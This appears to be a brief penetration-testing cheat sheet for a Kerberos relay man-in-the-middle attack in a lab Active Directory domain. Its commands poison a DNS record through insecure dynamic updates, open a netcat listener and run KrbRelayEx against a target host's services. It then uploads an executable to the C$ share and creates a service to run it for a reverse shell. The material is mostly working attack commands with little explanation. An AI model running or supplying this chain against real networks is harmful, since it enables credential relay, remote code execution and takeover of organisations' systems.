MANUAL: https://www.youtube.com/watch?v=fUqCL_NtVAo

Tools: 
* Krbrelayex-RPC
* adddns

KrbRelayEx-RPC is a tool designed for performing Man-in-the-Middle (MitM) attacks by relaying Kerberos AP-REQ tickets.

attacker IP - 192.168.212.11

1. Check that DNS zones with insecure updates enabled

2. Prepare setup of fake RPC server to listen to the event 
```bash
# replace DNS record using unsecure updates (if enabled)
python3 adddns.py --domain MYLAB.LOCAL --dnsip 192.168.212.21 --hostip 192.168.212.11 --hostname ADCS-MYLAB

# prepare listener
nc -nlvp 12345

#start relay tool, 192.168.212.43 - target 
sudo dotnet ./KrbRelayEx.dll -spn cifs/adcs-mylab.mylab.local -console -redirecthost 192.168.212.43 -redirectports 445,3389,80,443,1433,5985
```

3. when event happens and we capture interactive shell
```bash
use c$
put /home/andrea/s.exe temp\s.exe
service-create tamarro c:\temp\s.exe
#get reverse  shell
```